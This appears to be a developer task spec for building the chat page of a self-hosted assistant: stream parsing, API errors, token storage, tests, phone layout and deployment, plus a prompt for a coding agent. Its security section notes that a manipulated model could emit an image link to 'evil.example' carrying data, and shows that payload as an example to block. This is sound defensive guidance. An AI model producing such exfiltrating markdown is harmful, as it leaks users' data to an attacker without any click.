# Track B: the chat page (V1.2)

| | |
|---|---|
| Branch | `feature/trackB` in `atlas-apps` |
| Depends on | Track 0 merged in `atlas-apps`. Never waits for the real server |
| You own | `ui/` |
| Done when | `tracks/trackB/check.sh` prints `DONE`, and you've chatted with JARVIS from your phone |

## Start

You need Node 24 (`node --version`, or at least 22.22) and Python 3, which macOS already has.

```bash
git switch feature/trackB && git pull
git merge origin/main              # brings in Track 0
cd ui && npm ci && npx playwright install chromium
```

Paste this into Claude Code:

> Read CLAUDE.md, docs/api-contract.md and tracks/trackB/TRACK.md. Build the chat page in ui/ in the order given, and run the named tests after each step. Edit only files in ui/, and don't change ui/tests, the config files, the fake server or the contract to get a pass. If a test looks wrong, stop and explain. Finish when tracks/trackB/check.sh prints DONE, then commit and push.

Two terminals while you work:

```bash
python3 mock/atlas_mock.py         # the fake server. The token is: mock-token
cd ui && npm run dev               # http://127.0.0.1:5173
```

Type `/long`, `/error`, `/markdown` and the other messages from the end of the contract to see every situation.

## What already exists

`package.json` and its lock file, `vite.config.ts`, `tsconfig.json`, `playwright.config.ts`, and all the tests. What's missing is `index.html`, `public/`, `src/` and `deploy.sh`.

## What you're building

One dark page, HUD style, that works on the Mac and the phone: your message, JARVIS's answer appearing word by word, a Stop button, earlier conversations, and honest messages when something is wrong. `/hud`, `/wall` and the others come in V3, so don't add a router yet.

## Design

### Files

```
ui/index.html                  title, icons, manifest. No inline scripts
ui/public/manifest.webmanifest name "Atlas", display "standalone", icons
ui/src/main.tsx                starts React
ui/src/App.tsx                 token screen or chat
ui/src/lib/sse.ts              reads the stream. No React in here
ui/src/lib/api.ts              every call to Atlas. No React in here
ui/src/components/             TokenGate, ChatList, MessageList, Message, Composer
ui/src/style.css
ui/deploy.sh
```

### Reading the stream: `src/lib/sse.ts`

```ts
export type SseEvent = { event: string; data: Record<string, unknown> };
export async function* parseSse(stream: ReadableStream<Uint8Array>): AsyncGenerator<SseEvent>;
```

`EventSource` can't send a POST or a token, so read `response.body` yourself.

- One network chunk can hold half an event, or half an emoji. Use one `TextDecoder` with `{ stream: true }` for the whole stream, keep a text buffer, and act only on complete lines.
- A blank line ends an event. Lines starting with `:` are heartbeats. Accept `\r\n` too.
- An event that was cut off at the end is dropped, not guessed.
- In a `finally`, call `reader.cancel()`. That closes the connection when you stop early, and it's what frees the GPU.

### Talking to Atlas: `src/lib/api.ts`

```ts
export class AtlasError extends Error { code: string; status: number; retryAfter: number; requestId: string }

export class AtlasApi {
  constructor(token: string);
  status(): Promise<Status>;
  sessions(): Promise<Session[]>;
  messages(sessionId: string): Promise<Message[]>;
  deleteSession(sessionId: string): Promise<void>;
  chat(message: string, options?: {
    sessionId?: string; signal?: AbortSignal;
    onStart?: (sessionId: string) => void; onDelta?: (text: string) => void;
  }): Promise<{ sessionId: string; messageId: string; text: string }>;
}
```

Addresses are relative (`/v1/chat`). Vite passes them on while developing, and on the server the page and the API share one address. So there's no CORS and no address in the code.

| What happened | `code` |
|---|---|
| Atlas sent an error body | the code in it |
| An error page that isn't JSON | `unavailable` |
| `fetch` itself failed | `offline`, with a message that mentions Tailscale |
| An `error` event | the code in it, keeping the text so far |
| The stream ended without `done` | `connection_lost` |
| You pressed Stop | not an `AtlasError`. Let the `AbortError` through |

On `busy`, wait `retryAfter` seconds and try **once** more. Never retry after the answer has started, or the question is asked twice.

### The token

- Kept in `localStorage` under `atlas.token`. Trim it, because pasting adds spaces and line breaks. Check it with `status()` **before** saving.
- Any 401 later: forget it and show the token screen. Being offline is **not** a 401 and must never sign you out.
- Sign out removes everything the page stored.
- Never in the address bar, never in a `VITE_` variable. Vite copies those into the built files, where anyone who opens the page can read them. Test B12 looks for that.

### State

Keep the open conversation's id in `localStorage` under `atlas.session`. Make ids in the browser (`"web-" + crypto.randomUUID()`), so a new conversation needs no request. On load, fetch its messages. 404 just means it's new.

The easy bug here: you start a long answer, switch to another conversation, and words from the first one appear in the second. Give each request its own `AbortController`, abort it when switching, and ignore updates from any request that isn't the current one. Test B9 checks this.

React's strict mode runs effects twice while developing. Clean up in every effect, or you'll see double requests.

### An answer is text from a stranger

The model can be tricked by something it read, so its output must never control the page.

- Use `react-markdown` with `remark-gfm`. It doesn't run HTML by default. Never add `rehype-raw`, and never use `dangerouslySetInnerHTML`.
- **Block images** (`disallowedElements={["img"]}`). An answer containing `![x](https://evil.example/?data=...)` would send data out the moment it's shown, without a click.
- Links open with `target="_blank" rel="noopener noreferrer"`.
- The server sends a strict Content-Security-Policy, and the tests use the same one. No inline scripts, and no fonts or scripts from other sites.

### Behaviour

- Enter sends, Shift+Enter adds a line. Ignore Enter while `isComposing`, or typing with an input method sends half a word.
- Send is disabled when the box is blank. While an answer is running, a Stop button takes its place.
- Stay at the bottom while text arrives, unless the person scrolled up. Then leave them alone.
- Retry asks the same question again and replaces the failed answer. It doesn't add your message twice.
- Deleting asks first, inside the row. Don't use `confirm()`.

### Phone

- `font-size` of the message box at least `16px`, or iPhones zoom in when you tap it.
- Height `100dvh`, not `100vh`, or the browser's bar hides the message box.
- `min-width: 0` on grid and flex children, and `overflow-wrap: anywhere` on messages, or one long word makes the page scroll sideways.
- The conversation list becomes a panel behind a "Chats" button below about 700 px.

### Names the tests look for

Put these in `data-testid`:

| Name | On |
|---|---|
| `token-input`, `token-save` | the token screen. The input is `type="password"`. Errors there have `role="alert"` |
| `status` | the header: the model's name, or what's wrong |
| `sign-out`, `toggle-chats` | buttons in the header. `toggle-chats` is only visible on narrow screens |
| `messages` | the scrolling list, with `aria-live="polite"` |
| `message-user` | your message, exactly as typed |
| `message-assistant` | the rendered answer and nothing else |
| `thinking` | shown until the first word |
| `message-error`, `retry` | below a failed answer |
| `composer`, `send`, `stop` | the message box (a `textarea` with a label) and its buttons |
| `new-chat` | starts a new conversation |
| `chat-row` | one line in the list, holding the next three |
| `chat-item`, `delete-chat`, `confirm-delete` | open it, ask to delete, really delete |

### Look

Near-black background, cyan as the one accent, system fonts, thin lines. Movement only where it means something: a soft pulse while thinking. Respect `prefers-reduced-motion`. Keep it quick: no component library.

## Steps

| Step | Write | Then run, in `ui/` |
|---|---|---|
| 1 | `src/lib/sse.ts` | `npx vitest run sse` |
| 2 | `src/lib/api.ts` | `npx vitest run api` |
| 3 | `index.html`, `public/`, `main.tsx`, the token screen | `npx playwright test --project desktop -g B4` |
| 4 | Messages, message box, streaming, Stop | `-g "B5\|B6\|B8"` |
| 5 | Errors and Retry | `-g B7` |
| 6 | Conversation list | `-g B9` |
| 7 | Markdown and safety | `-g "B11\|B12"` |
| 8 | Phone layout | `npx playwright test -g B10` |
| 9 | `deploy.sh` | `npx vitest run deploy` |
| 10 | Everything | `tracks/trackB/check.sh` |

To watch a test happen: `npx playwright test --ui`.

## Scenarios and tests

| # | Scenario | File |
|---|---|---|
| B1 | The stream is read correctly wherever the network cuts it, even inside an emoji | `unit/sse.test.ts` |
| B2 | Requests carry the token in the header only | `unit/api.test.ts` |
| B3 | Every kind of failure becomes one clear error. Busy is retried once | |
| B4 | Token: asked once, wrong, revoked, signed out | `e2e/chat.spec.ts` |
| B5 | A conversation, streaming, keyboard, thinking sign | |
| B6 | Stop keeps the text and lets you go on | |
| B7 | Broken answer, lost connection, too many requests, Atlas off, Tailscale off | |
| B8 | Events from a newer server don't break the page | |
| B9 | Reload, new conversation, going back, deleting, switching during an answer | |
| B10 | Fits a phone, doesn't fight your scrolling, home screen, labels | |
| B11 | HTML, images, links and scripts in an answer can't do anything | `e2e/security.spec.ts` |
| B12 | No token, address or outside link in the built files | |
| B13 | Publishing builds first and never ships a broken build | `unit/deploy.test.ts` |

The browser tests run twice, as a desktop and as a phone, on the built page with the real security policy.

## The demo

`deploy.sh` runs `npm run build`, then `rsync -az --delete dist/` to `${ATLAS_SSH:-abhi@abhi-home}:${ATLAS_UI_PATH:-atlas/ui}/`.

1. On the server, once: `mkdir -p ~/atlas/ui`, add `ATLAS_UI_DIR=/home/abhi/atlas/ui` to `.env`, and `sudo systemctl restart atlas`.
2. On the Mac: `ui/deploy.sh`.
3. On the phone, with Tailscale on: open the `https://` address, paste the phone's own token, and add it to the home screen. Ask JARVIS something from the couch.

On an iPhone, also run `npx playwright install webkit && WEBKIT=1 npm run e2e` once. It's the closest test to Safari.

## Not in this track

The microphone button (it comes with V1.3, after Track D), the HUD and wall pages (V3), settings, themes, and more than one user.
